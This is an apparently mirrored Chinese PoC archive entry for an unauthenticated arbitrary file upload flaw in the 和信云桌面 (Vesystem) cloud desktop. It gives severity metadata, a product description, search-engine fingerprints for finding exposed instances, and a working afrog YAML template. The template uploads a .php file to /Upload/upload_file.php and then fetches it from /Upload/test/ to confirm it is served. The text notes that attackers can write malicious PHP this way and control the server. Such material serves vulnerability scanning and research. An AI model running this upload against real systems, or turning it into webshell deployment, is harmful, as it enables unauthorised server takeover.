---
title: 'vesystem-upload-file: 和信云桌面未授权任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 和信云桌面
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vesystem-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/c-LRNyDuklWoJ4wS8nTL-0jWGVZYt-wFhRrz1Fg4Z7L4YV8OcHDDp8y_tiT3AnJmr7yBrnoA-YKLO9IHUSruUrOq_-78kGjLQNwCRP7TjUoE70C3LTSSoSRy4w
references:
- https://developer.aliyun.com/article/1159807
- https://mdr.skyeye.qianxin.com/forum/share/80
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/VENGD_Arbitrary_File_Upload.json
- https://avd.aliyun.com/detail?id=AVD-2021-888790
- https://qkl.seebug.org/vuldb/ssvid-99192
- https://cn-sec.com/archives/596516.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%92%8C%E4%BF%A1%E5%88%9B%E5%A4%A9%E4%BA%91%E6%A1%8C%E9%9D%A2%E7%B3%BB%E7%BB%9F-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C-RCE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/kelenwait/article/details/118771228
---

# vesystem-upload-file: 和信云桌面未授权任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/c-LRNyDuklWoJ4wS8nTL-0jWGVZYt-wFhRrz1Fg4Z7L4YV8OcHDDp8y_tiT3AnJmr7yBrnoA-YKLO9IHUSruUrOq_-78kGjLQNwCRP7TjUoE70C3LTSSoSRy4w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：和信云桌面
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

和信创天下一代云桌面系统融合了VDI、VOI、IDV三大架构优势的云桌面产品，实现了前后端混合计算，兼顾移动办公和窄带环境下3D高清播放和外设硬件全兼容，满足大规模终端的管理、安全、运维需求。2021HW期间，爆出和信创天下一代云桌面爆出文件上传漏洞，攻击者可利用该漏洞写入php恶意代码，从而控制服务器。body="和信下一代云桌面"zoomEy：title:和信下一代云桌面

## PoC

```yaml
id: vesystem-upload-file

info:
  name: 和信云桌面未授权任意文件上传
  severity: critical
  author: 数星星
  verified: true
  description: |
    和信创天下一代云桌面系统融合了VDI、VOI、IDV三大架构优势的云桌面产品，实现了前后端混合计算，兼顾移动办公和窄带环境下3D高清播放和外设硬件全兼容，满足大规模终端的管理、安全、运维需求。2021HW期间，爆出和信创天下一代云桌面爆出文件上传漏洞，攻击者可利用该漏洞写入php恶意代码，从而控制服务器。
    body="和信下一代云桌面"
    zoomEy：title:和信下一代云桌面
  reference:
    - https://www.secpulse.com/archives/158674.html

set:
  r1: randomInt(10000, 99999)
  r2: randomLowercase(32)
  md5str: md5(r2)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /Upload/upload_file.php?l=test
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}} 
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{r1}}.php\"\r\n\
        Content-Type: image/avif\r\n\
        \r\n\
        {{md5str}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'_Requst:<br>')
  r1:
    request:
      method: GET
      path: /Upload/test/{{r1}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5str))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_vesystem-upload-file-和信云桌面未授权任意文件上传.yaml`](../../pocs/2025/2025_vesystem-upload-file-和信云桌面未授权任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vesystem-upload-file.yaml
- https://developer.aliyun.com/article/1159807
- https://mdr.skyeye.qianxin.com/forum/share/80
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/VENGD_Arbitrary_File_Upload.json
- https://avd.aliyun.com/detail?id=AVD-2021-888790
- https://qkl.seebug.org/vuldb/ssvid-99192
- https://cn-sec.com/archives/596516.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%92%8C%E4%BF%A1%E5%88%9B%E5%A4%A9%E4%BA%91%E6%A1%8C%E9%9D%A2%E7%B3%BB%E7%BB%9F-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C-RCE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/kelenwait/article/details/118771228
